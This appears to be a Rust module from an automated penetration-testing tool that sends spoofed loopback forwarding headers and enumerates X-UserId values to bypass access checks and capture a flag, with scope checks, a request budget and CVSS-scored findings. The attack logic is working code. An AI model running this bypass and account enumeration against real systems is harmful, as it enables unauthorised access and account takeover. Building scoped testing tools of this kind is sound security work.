//! Header-based access-control bypass.
//!
//! Applications frequently trust `X-Forwarded-For` / `X-Real-IP` for an
//! internal-only check. This module replays the observed body to endpoints with
//! each common forwarding header set to loopback and reports a captured flag.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::{json, Map, Value};
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, ParamLocation, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum HeaderBypassError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct HeaderBypassInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct HeaderBypassSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const HEADERS: &[(&str, &str)] = &[
    ("X-Forwarded-For", "127.0.0.1"),
    ("X-Forwarded-For", "localhost"),
    ("X-Real-IP", "127.0.0.1"),
    ("X-Originating-IP", "127.0.0.1"),
    ("X-Remote-IP", "127.0.0.1"),
    ("X-Client-IP", "127.0.0.1"),
    ("Forwarded", "for=127.0.0.1"),
    ("True-Client-IP", "127.0.0.1"),
];

pub async fn run(input: HeaderBypassInput) -> Result<HeaderBypassSummary, HeaderBypassError> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| HeaderBypassError::Setup(error.to_string()))?;
    let assets = input.store.list_assets(input.engagement_id)?;
    let mut endpoints = input.store.list_endpoints(input.engagement_id)?;
    endpoints.sort_by_key(|endpoint| {
        let path = endpoint.path.to_ascii_lowercase();
        usize::from(
            !["dashboard", "profile", "user", "admin", "account", "me"]
                .iter()
                .any(|keyword| path.contains(keyword)),
        )
    });
    let mut summary = HeaderBypassSummary::default();

    for endpoint in &endpoints {
        if summary.attempted >= input.max_requests {
            break;
        }
        if !matches!(
            endpoint.method.to_ascii_uppercase().as_str(),
            "POST" | "PUT" | "PATCH" | "GET"
        ) {
            continue;
        }
        let Some(asset) = assets.iter().find(|asset| asset.id == endpoint.asset_id) else {
            continue;
        };
        let Ok(url) = Url::parse(&format!(
            "{}{}",
            asset.value.trim_end_matches('/'),
            endpoint.path
        )) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        let is_json = endpoint
            .params
            .iter()
            .any(|param| param.location == ParamLocation::Json)
            || endpoint
                .content_type
                .as_deref()
                .map(|value| value.to_ascii_lowercase().contains("json"))
                .unwrap_or(false);
        let mut fields: Vec<(String, String)> = endpoint
            .params
            .iter()
            .filter(|param| matches!(param.location, ParamLocation::Body | ParamLocation::Json))
            .map(|param| {
                (
                    param.name.clone(),
                    param.sample.clone().unwrap_or_else(|| "test".to_string()),
                )
            })
            .collect();
        if endpoint.method.eq_ignore_ascii_case("GET") && !fields.is_empty() {
            fields.clear();
        }

        for (name, value) in HEADERS {
            if summary.attempted >= input.max_requests {
                break;
            }
            if endpoint.method.eq_ignore_ascii_case("GET") && !fields.is_empty() {
                break;
            }
            let request_url = url.clone();
            let method = endpoint.method.to_ascii_uppercase();
            let body = if fields.is_empty() {
                None
            } else if is_json {
                let mut object = Map::new();
                for (key, value) in &fields {
                    object.insert(key.clone(), json!(value));
                }
                Some(serde_json::to_string(&Value::Object(object))?)
            } else {
                let mut serializer = url::form_urlencoded::Serializer::new(String::new());
                for (key, value) in &fields {
                    serializer.append_pair(key, value);
                }
                Some(serializer.finish())
            };
            let mut builder = match method.as_str() {
                "POST" => client.post(request_url.clone()),
                "PUT" => client.put(request_url.clone()),
                "PATCH" => client.patch(request_url.clone()),
                _ => client.get(request_url.clone()),
            };
            for (header, header_value) in &input.session_headers {
                builder = builder.header(header, header_value);
            }
            builder = builder.header(*name, *value);
            if let Some(body) = body {
                builder = builder
                    .header(
                        reqwest::header::CONTENT_TYPE,
                        if is_json {
                            "application/json"
                        } else {
                            "application/x-www-form-urlencoded"
                        },
                    )
                    .body(body);
            }
            summary.attempted += 1;
            let Ok(response) = builder.send().await else {
                continue;
            };
            let status = response.status().as_u16();
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding = create_finding(&input, endpoint.path.as_str(), name, status, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }

        // Trusted numeric user-id headers are a direct account-switch
        // primitive. Enumerate a small id window around the seeded users.
        let lower_path = endpoint.path.to_ascii_lowercase();
        if ["dashboard", "profile", "user", "admin", "account", "me"]
            .iter()
            .any(|keyword| lower_path.contains(keyword))
        {
            for header_name in ["X-UserId", "X-User-Id"] {
                for value in (10_000_u64..=10_100).chain([1, 2, 3, 4, 5, 10_032]) {
                    if summary.attempted >= input.max_requests {
                        break;
                    }
                    let mut builder = client.get(url.clone());
                    for (header, header_value) in &input.session_headers {
                        builder = builder.header(header, header_value);
                    }
                    builder = builder.header(header_name, value.to_string());
                    summary.attempted += 1;
                    let Ok(response) = builder.send().await else {
                        continue;
                    };
                    let status = response.status().as_u16();
                    let text = response.text().await.unwrap_or_default();
                    let Some(flag) = dh_core::flag::find_flag(&text) else {
                        continue;
                    };
                    let finding =
                        create_finding(&input, endpoint.path.as_str(), header_name, status, &flag)?;
                    summary.flag = Some(flag);
                    summary.finding_id = Some(finding);
                    return Ok(summary);
                }
            }
        }
    }
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, HeaderBypassError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| HeaderBypassError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &HeaderBypassInput,
    path: &str,
    header: &str,
    status: u16,
    flag: &str,
) -> Result<FindingId, HeaderBypassError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| HeaderBypassError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("header trust bypass on {path} using {header}"),
        class: VulnClass::AuthBypass,
        cwe: Some("CWE-290".to_string()),
        endpoint_id: None,
        param: Some(header.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A client-supplied forwarding header satisfied an internal-only check and returned a flag."
                .to_string(),
        ),
        remediation: Some(
            "Do not trust forwarding headers from the client; enforce network-level access controls or a verified proxy allow-list."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "header-bypass".to_string(),
        validated_by: Some("header-bypass".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"path": path, "header": header, "status": status, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("header-bypass-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "header-bypass"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "header-bypass",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path, "header": header}),
    )?;
    Ok(finding.id)
}
